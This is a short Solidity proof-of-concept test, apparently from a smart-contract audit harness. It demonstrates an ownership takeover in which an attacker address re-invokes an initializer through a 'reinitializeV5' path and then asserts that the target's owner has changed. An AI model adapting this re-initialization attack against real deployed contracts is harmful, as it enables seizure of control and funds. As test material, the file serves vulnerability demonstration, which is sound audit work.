// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_230_L01_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        address attacker = address(0xBEEF);
        _attacker(attacker);
        _victim(blueprint.owner());
        _protocol(address(blueprint));

        address ownerBefore = blueprint.owner();
        bytes memory data = abi.encodeWithSignature("initialize()");

        bool ok = _bypass("reinitializeV5", address(blueprint), data);
        assertTrue(ok, "reinitializer(5) did not succeed");
        assertTrue(blueprint.owner() != ownerBefore, "ownership unchanged");
    }
}
